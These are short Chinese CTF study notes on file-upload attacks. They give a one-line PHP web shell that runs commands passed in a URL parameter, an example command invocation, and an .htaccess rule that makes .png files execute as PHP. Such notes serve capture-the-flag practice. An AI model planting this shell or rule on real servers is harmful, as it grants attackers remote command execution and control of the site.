# CTF 笔记 - 文件上传

# 一句话木马
```php
<?php @eval($_GET['x']); ?>
```

使用方式: `simpleshell.php?x=system('whoami');`
记得一定要在后面加 **;**

# 显示文件内容 (用于含有 <?php)
`highlight_file(file_path)` (php内置函数)

# .htaccess 漏洞原理
```
AddType application/x-httpd-php .png
```

让png也解析为php